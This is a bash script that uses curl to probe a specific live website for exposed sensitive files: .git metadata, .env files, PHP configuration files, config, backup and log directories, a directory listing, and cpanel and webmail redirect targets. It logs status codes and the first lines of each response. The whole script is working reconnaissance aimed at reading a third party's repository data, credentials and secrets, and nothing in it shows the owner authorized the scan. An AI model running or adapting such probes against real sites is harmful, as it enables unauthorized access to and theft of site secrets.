#!/bin/bash
exec > out.log 2>&1
set -x
B=https://seeds.ca
for u in .git/HEAD .git/config seedsx/.git/HEAD seedsx/.git/config seeds/.git/HEAD _config/ seedsx/_config/ _myseedconfig.php seedsx/_myseedconfig.php seedsx/seeds_def_sample.php seeds/seeds_def1.php seeds_log/ backup/ backups/ .env seedsx/.env; do
  code=$(curl -sS -m 15 -o /tmp/c -w '%{http_code}' "$B/$u"); echo "### $u -> $code"; head -c 300 /tmp/c | tr -d '\r' | head -8; echo; done
echo "=== dirlisting root-ish ==="
curl -sS -m 15 "$B/seedsx/" | head -c 500; echo
echo "=== cpanel redirect target ==="
curl -sS -m 15 "$B/cpanel" | grep -oE 'https?://[^" ]+' | head -10
curl -sS -m 15 "$B/webmail" | grep -oE 'https?://[^" ]+' | head -10
echo DONE
